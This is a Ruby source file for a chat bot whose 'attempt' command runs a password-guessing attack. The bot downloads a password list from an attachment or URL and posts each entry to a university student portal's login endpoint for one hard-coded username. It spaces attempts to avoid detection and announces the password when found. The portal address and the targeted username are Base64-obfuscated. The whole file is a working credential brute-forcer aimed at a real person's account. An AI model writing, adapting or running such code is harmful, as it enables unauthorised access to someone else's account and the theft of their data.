class Sunny

  def self.try_password(username, password)
    uri = URI.parse(Base64.decode64("aHR0cHM6Ly9wb3J0YWxhY2FkZW1pY28uaXNjdGVtLmFjLm16L25ldHBhL2FqYXg="))
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = true

    params = {
      "_formsubmitstage" => "loginstage",
      "_formsubmitname" => "login",
      "ajax_mode" => "true",
      "_user" => username,
      "_pass" => password
    }

    request = Net::HTTP::Post.new(uri.path, {
      "Content-Type" => "application/x-www-form-urlencoded",
      "Referer" => Base64.decode64("aHR0cHM6Ly9wb3J0YWxhY2FkZW1pY28uaXNjdGVtLmFjLm16Lw==")
    })
    request.body = params.map { |k, v| "#{k}=#{URI.encode_www_form_component(v)}" }.join("&")

    response = http.request(request)
    body = response.body

    if body.include?("\"success\":true")
      return :success
    elsif body.include?("Palavra chave errada")
      return :wrong_password
    else
      return :user_not_found
    end
  end

  BOT.command :attempt do |event, *args|
    require 'net/http'
    require 'uri'

    TARGET_USER = Base64.decode64("ZmNvcm5lbGlv")
    INTERVAL = 0.8
  
    # Phase 2: Get passwords from attachment or URL
    passwords = []
    source = "unknown"

    if !event.message.attachments.empty? && event.message.attachments.first.filename =~ /\.txt$/
      attachment = event.message.attachments.first
      begin
        body = Sunny.fetch_url(attachment.url)
        passwords = body.split("\n").map(&:strip).reject(&:empty?)
        source = "attached file"
      rescue => e
        event.channel.send("Failed to download attachment: #{e.message}")
        return
      end
    elsif args.length > 0
      url = args.join(" ")
      if url =~ /^https?:\/\//
        begin
          body = Sunny.fetch_url(url)
          passwords = body.split("\n").map(&:strip).reject(&:empty?)
          source = "URL"
        rescue => e
          event.channel.send("Failed to download from URL: #{e.message}")
          return
        end
      else
        event.channel.send("No attachment found. Provide a .txt file or a URL starting with http(s)://")
        return
      end
    else
      event.channel.send("Provide either an attached .txt file or a password list URL.")
      return
    end

    event.channel.send("Phase 2: Testing #{passwords.size} passwords from #{source}...")

    passwords.each_with_index do |pass, i|
      next if pass.empty?

      result = try_password(TARGET_USER, pass)
      if result == :success
        event.channel.send("🔓 **PASSWORD FOUND!** `#{pass}` (line #{i + 1})")
        return
      end

      if (i + 1) % 100 == 0
        event.channel.send("Progress: #{i + 1}/#{passwords.size}")
      end

      sleep(INTERVAL)
    end

    event.channel.send("❌ Exhausted all attempts. Password not found.")
  end


end